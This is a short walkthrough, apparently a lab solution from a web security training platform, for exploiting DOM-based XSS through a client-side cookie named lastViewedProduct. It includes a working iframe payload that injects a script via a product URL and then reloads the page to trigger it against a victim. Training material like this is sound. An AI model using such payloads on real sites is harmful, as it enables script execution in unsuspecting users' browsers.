1. Notice that the home page uses a client-side cookie called `lastViewedProduct`, whose value is the URL of the last product page that the user visited.
2. Go to the exploit server and add the following `iframe` to the body, remembering to replace `YOUR-LAB-ID` with your lab ID:
    
    `<iframe src="https://YOUR-LAB-ID.web-security-academy.net/product?productId=1&'><script>print()</script>" onload="if(!window.x)this.src='https://YOUR-LAB-ID.web-security-academy.net';window.x=1;">`
1. Store the exploit and deliver it to the victim.